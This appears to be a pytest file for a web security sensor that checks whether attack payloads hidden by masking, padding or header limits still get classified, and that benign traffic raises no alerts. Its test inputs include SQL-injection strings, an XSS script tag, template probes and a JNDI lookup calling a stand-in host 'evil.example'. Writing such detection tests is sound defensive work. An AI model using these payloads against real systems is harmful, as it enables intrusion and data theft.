"""ADR-0007 C: the Gate labels attack shapes that its own masking / size limits hid from the server (classes only).

Audit #20 (``token:`` in front of a payload masks it), #31 (Cookie / X-Api-Key values masked wholesale), #21 (a
payload padded past the capture limit). A payload the server can still read gets no label (no double alert).
"""

from __future__ import annotations

import pytest
from gate_helpers import FakeServer, GateFactory, client_for, events_of

from tokiwa import payload_shapes
from tokiwa.gate import capture

LABEL = payload_shapes.HIDDEN_SIGNALS_LABEL


async def _event(make_gate: GateFactory, fake_server: FakeServer, **request: object) -> dict:
    app, gate = await make_gate()
    async with client_for(app) as c:
        await c.request(**request)  # type: ignore[arg-type]
    (event,) = await events_of(gate, fake_server)
    return event


async def test_payload_cut_by_the_field_limit_is_labelled(
    make_gate: GateFactory, fake_server: FakeServer
) -> None:
    """#21: a payload in the middle of a query longer than gate.capture_field_chars + capture_tail_chars is cut out.

    The window is the server's inspection window (8192 + 4096): a query padded to 2100 (the old llm.redaction cut
    at 2048) or with the payload at the end is now stored in full (#185, see the test below).
    """
    event = await _event(
        make_gate,
        fake_server,
        method="GET",
        url="/search?pad=" + "a" * 13_000 + "&q=1' OR 1=1--&z=" + "b" * 5000,
    )
    assert "1=1" not in event["http"]["query"]
    assert payload_shapes.parse_label(event["labels"][LABEL]) == [("sqli", "query")]
    assert "gate:hidden_signals" in event["tags"]
    assert "gate:truncated" in event["tags"]
    omitted = int(
        event["labels"]["gate.truncated"].removeprefix("query:")
    )  # chars left out, the middle of the query
    assert 5000 < omitted < 6000
    assert f"...[truncated {omitted} chars]..." in event["http"]["query"]


@pytest.mark.parametrize(("pad", "cut"), [(2100, False), (8200, False), (20_000, True)])
async def test_padding_in_front_of_a_payload_no_longer_hides_it(
    make_gate: GateFactory, fake_server: FakeServer, pad: int, cut: bool
) -> None:
    """#185: 2100 characters used to push the payload past the 2048-character cut; so did 8200 or 20,000.

    8192 + 4096 characters are kept whole; beyond that the end of the query is kept (and the cut recorded).
    """
    event = await _event(
        make_gate, fake_server, method="GET", url="/search?pad=" + "a" * pad + "&q=1' OR 1=1--"
    )
    assert event["http"]["query"].endswith("1=1--")
    assert LABEL not in event["labels"]  # visible to the server's own detectors: no second alert
    assert ("gate:truncated" in event["tags"]) is cut


async def test_payload_in_cookie_is_labelled(make_gate: GateFactory, fake_server: FakeServer) -> None:
    event = await _event(
        make_gate,
        fake_server,
        method="GET",
        url="/",
        headers={"Cookie": "sid=1' UNION SELECT password FROM users--"},
    )
    assert event["http"]["headers"]["cookie"].startswith("[REDACTED")
    assert ("sqli", "header:cookie") in payload_shapes.parse_label(event["labels"][LABEL])


async def test_payload_behind_as_many_headers_as_a_web_server_takes_is_labelled(
    make_gate: GateFactory, fake_server: FakeServer
) -> None:
    """Apache's defaults (100 lines of 8190 bytes): the last line is not in the event, and still classified."""
    headers = [(f"x-pad-{i}", "a" * 8000) for i in range(90)] + [("x-last", "1' OR 1=1--")]
    event = await _event(make_gate, fake_server, method="GET", url="/", headers=headers)
    assert "x-last" not in event["http"]["headers"]
    assert ("sqli", "header:x-last") in payload_shapes.parse_label(event["labels"][LABEL])


async def test_hidden_header_text_is_searched_up_to_a_limit(
    make_gate: GateFactory, fake_server: FakeServer, monkeypatch: pytest.MonkeyPatch
) -> None:
    """One value was always cut, a hundred of them were not: megabytes of headers held the Gate for a second."""
    limit = 100_000
    monkeypatch.setattr(capture, "MAX_HIDDEN_HEADER_CHARS", limit)
    searched: list[int] = []
    real = payload_shapes.hidden_classes

    def spy(raw: str | None, shown: str | None) -> set[str]:
        if raw and raw != shown:
            searched.append(min(len(raw), payload_shapes.MAX_SCAN_CHARS))
        return real(raw, shown)

    monkeypatch.setattr(payload_shapes, "hidden_classes", spy)
    # 95 names, of which 64 minus the client's own are in the event: these are past them, so all of their text is hidden.
    headers = [(f"x-pad-{i}", "a" * 9000) for i in range(95)]
    event = await _event(make_gate, fake_server, method="GET", url="/", headers=headers)
    assert limit <= sum(searched) < limit + 9000
    assert "gate:hidden_scan_limit" in event["tags"]  # not the same as "nothing was hidden"


async def test_payload_padded_past_the_capture_limit(make_gate: GateFactory, fake_server: FakeServer) -> None:
    """A payload in the middle of a body larger than capture_body_bytes + capture_tail_chars is only classified."""
    body = "a=" + "x" * 20_000 + "&b=${jndi:ldap://evil.example/a}&c=" + "y" * 6000
    event = await _event(
        make_gate,
        fake_server,
        method="POST",
        url="/form",
        content=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    assert "jndi" not in (event["http"].get("request_body") or "")
    assert ("template", "body_beyond") in payload_shapes.parse_label(event["labels"][LABEL])
    assert event["labels"]["gate.truncated"].startswith("body:")


async def test_payload_after_the_padding_is_captured_by_the_body_tail(
    make_gate: GateFactory, fake_server: FakeServer
) -> None:
    """#185: the payload at the end of a long body is stored (and not reported a second time as hidden)."""
    body = "a=" + "x" * 20_000 + "&b=${jndi:ldap://evil.example/a}"
    event = await _event(
        make_gate,
        fake_server,
        method="POST",
        url="/form",
        content=body,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    shown = event["http"]["request_body"]
    assert shown.endswith("${jndi:ldap://evil.example/a}")
    assert "...[truncated " in shown and shown.startswith("a=xxxx")
    assert LABEL not in event["labels"]
    assert event["http"]["request_body_size"] == len(body)


async def test_visible_payload_is_not_labelled_twice(make_gate: GateFactory, fake_server: FakeServer) -> None:
    event = await _event(make_gate, fake_server, method="GET", url="/search?q=1' OR 1=1--")
    assert "1=1--" in event["http"]["query"]  # unmasked: the server's detectors see it themselves
    assert LABEL not in event["labels"]


async def test_benign_masked_values_are_not_labelled(make_gate: GateFactory, fake_server: FakeServer) -> None:
    event = await _event(
        make_gate,
        fake_server,
        method="GET",
        url="/login?token=abc123def456&password=hunter2",
        headers={"Cookie": "sid=s%3Aabcdef.0123456789", "Authorization": "Bearer eyJabc.def.ghi"},
    )
    assert LABEL not in event["labels"]


@pytest.mark.parametrize(
    "payload",
    [
        "1 AND 1=2",
        "1 or (1=1)",
        "1 AND (SELECT 1 FROM information_schema.tables LIMIT 1)=1",
        "(select password from users where id=1)",
        "(SELECT version())",
        "( select * from t)",
    ],
)
def test_sql_without_a_quote(payload: str) -> None:
    """A number in the query needs no quote to break out of. Found by naming fields (ADR-0011 S2) on the CI data set."""
    assert payload_shapes.classify(payload) == {"sqli"}


@pytest.mark.parametrize("payload", ["${7*7}", "a${ 7 * 7 }b", "%24%7B7%2A7%7D"])
def test_the_usual_template_probe(payload: str) -> None:
    assert payload_shapes.classify(payload) == {"template"}


@pytest.mark.parametrize(
    "text",
    [
        "(select an item from the list)",
        "Please (select one from the list) and send",
        "rooms 3 and 4 = free",
        "size and 10=10mm",
        "a and b = c",
        "${user.name}",
        "${PRICE}",
        "costs $7*7",
    ],
)
def test_ordinary_text_is_not_classified(text: str) -> None:
    assert payload_shapes.classify(text) == set()


def test_classifier_and_label_round_trip() -> None:
    assert payload_shapes.classify("1%27%20OR%201%3D1--") == {"sqli"}
    assert payload_shapes.classify("${jndi:ldap://x}") == {"template", "ssrf"}
    assert payload_shapes.classify("plain text, nothing here") == set()
    assert payload_shapes.hidden_classes("q=1' or 1=1", "q=1' or 1=1") == set()
    label = payload_shapes.format_label({"query": {"sqli", "xss"}, "header:cookie": {"sqli"}})
    assert label == "sqli@header:cookie,sqli@query,xss@query"
    assert payload_shapes.parse_label(label + ",bogus@x,noat") == [
        ("sqli", "header:cookie"),
        ("sqli", "query"),
        ("xss", "query"),
    ]


def _benign_exchanges() -> list[tuple[str, object]]:
    import json
    from pathlib import Path

    from tokiwa.gate.capture import BodyCapture, Exchange

    cases = json.loads((Path(__file__).parents[1] / "detect" / "fixtures" / "web_benign.json").read_text())[
        "cases"
    ]
    out = []
    for c in cases:
        headers = [
            (b"host", b"shop.example"),
            (b"user-agent", b"Mozilla/5.0 (X11; Linux x86_64) Chrome/130.0"),
        ]
        headers += [(k.encode("latin-1"), v.encode("latin-1")) for k, v in (c.get("headers") or {}).items()]
        if c.get("content_type"):
            headers.append((b"content-type", c["content_type"].encode("latin-1")))
        body = BodyCapture(4096)
        if c.get("body"):
            body.feed(c["body"].encode("utf-8"))
        body.complete = True
        ex = Exchange(
            method=c.get("method", "GET"),
            scheme="https",
            path=c.get("path", "/"),
            query=c.get("query") or "",
            raw_headers=headers,
            client_ip="203.0.113.7",
            client_port=40000,
            body=body,
        )
        ex.status = c.get("status", 200)
        out.append((c["name"], ex))
    return out


def test_benign_fixtures_raise_no_hidden_signal(settings) -> None:  # type: ignore[no-untyped-def]
    """False-positive guard: the 51 benign web fixtures (browsing, APIs, cookies, tokens) get no label."""
    from tokiwa.gate.capture import EventBuilder

    builder = EventBuilder(sensor_id="gate-x", capture_body_bytes=4096, redaction=settings.llm.redaction)
    flagged = {
        name: ev.labels[LABEL]
        for name, ex in _benign_exchanges()
        for ev in builder.build(ex)
        if LABEL in ev.labels
    }  # type: ignore[arg-type]
    assert flagged == {}


def test_secret_param_keeps_attack_payloads_visible(settings) -> None:  # type: ignore[no-untyped-def]
    """ADR-0007 B: 'token:' in front of a payload no longer hides it; real secrets stay masked."""
    from tokiwa.llm.redact import redact_headers, redact_text

    cfg = settings.llm.redaction
    assert redact_text("q=token:'%20OR%201=1--", cfg) == "q=token:'%20OR%201=1--"
    assert redact_text("token=abc<script>alert(1)</script>", cfg) == "token=abc<script>alert(1)</script>"
    # Real secrets, including ones with quotes / percent-encoded quotes, stay masked.
    for secret in (
        "password=hunter2",
        "password=a%27b",
        "token=deadbeefcafebabe0123",
        "api_key=sk_live_51Habc",
    ):
        assert "[REDACTED:secret]" in (redact_text(secret, cfg) or ""), secret
    # Header-name masking is not affected: a payload in a Cookie stays masked (C reports its class).
    assert redact_headers({"cookie": "sid=1' UNION SELECT 1--"}, cfg)["cookie"] == "[REDACTED:cookie]"


async def test_payload_behind_token_now_reaches_the_signature_detectors(
    make_gate: GateFactory, fake_server: FakeServer
) -> None:
    event = await _event(make_gate, fake_server, method="GET", url="/search?q=token:' OR 1=1--")
    assert "1=1--" in event["http"]["query"]  # visible: web.sqli sees it at full severity
    assert LABEL not in event["labels"]  # so nothing is reported as hidden


def test_random_tokens_never_classify_nor_leak(settings) -> None:  # type: ignore[no-untyped-def]
    """Fuzz: JWT-shaped, hex, UUID and base64url secrets are never an 'attack shape', so B never unmasks them and C
    never reports them (they are masked on every request that carries them)."""
    import base64
    import random
    import uuid

    from tokiwa.llm.redact import redact_text

    rng = random.Random(7)

    def b64u(n: int) -> str:
        return base64.urlsafe_b64encode(rng.randbytes(n)).decode().rstrip("=")

    cfg = settings.llm.redaction
    for i in range(20_000):
        kind = i % 4
        token = (
            f"eyJ{b64u(18)}.{b64u(48)}.{b64u(32)}"
            if kind == 0
            else rng.randbytes(16).hex()
            if kind == 1
            else str(uuid.UUID(int=rng.getrandbits(128)))
            if kind == 2
            else b64u(rng.randint(16, 64))
        )
        assert payload_shapes.classify(token) == set(), token
        assert "[REDACTED:secret]" in (redact_text("token=" + token, cfg) or ""), token


def test_realistic_cookie_headers_do_not_classify() -> None:
    """Cookie syntax ('; id=42', '; sh=1') once matched the cmdi shape: every such request raised a false alert."""
    for cookie in (
        "_ga=GA1.1.123456789.1700000000; _gid=GA1.1.987; id=42; theme=dark",
        "sid=s%3AaBcD.eFgH; sh=1; nc=2; cat=books; uname=bob; lang=ja",
        "x=1;id=9;curl=off;bash=0",
        "csrftoken=Zx9fK2; sessionid=8f2c1e; __Host-pref=v=1&c=2",
    ):
        assert payload_shapes.classify(cookie) == set(), cookie
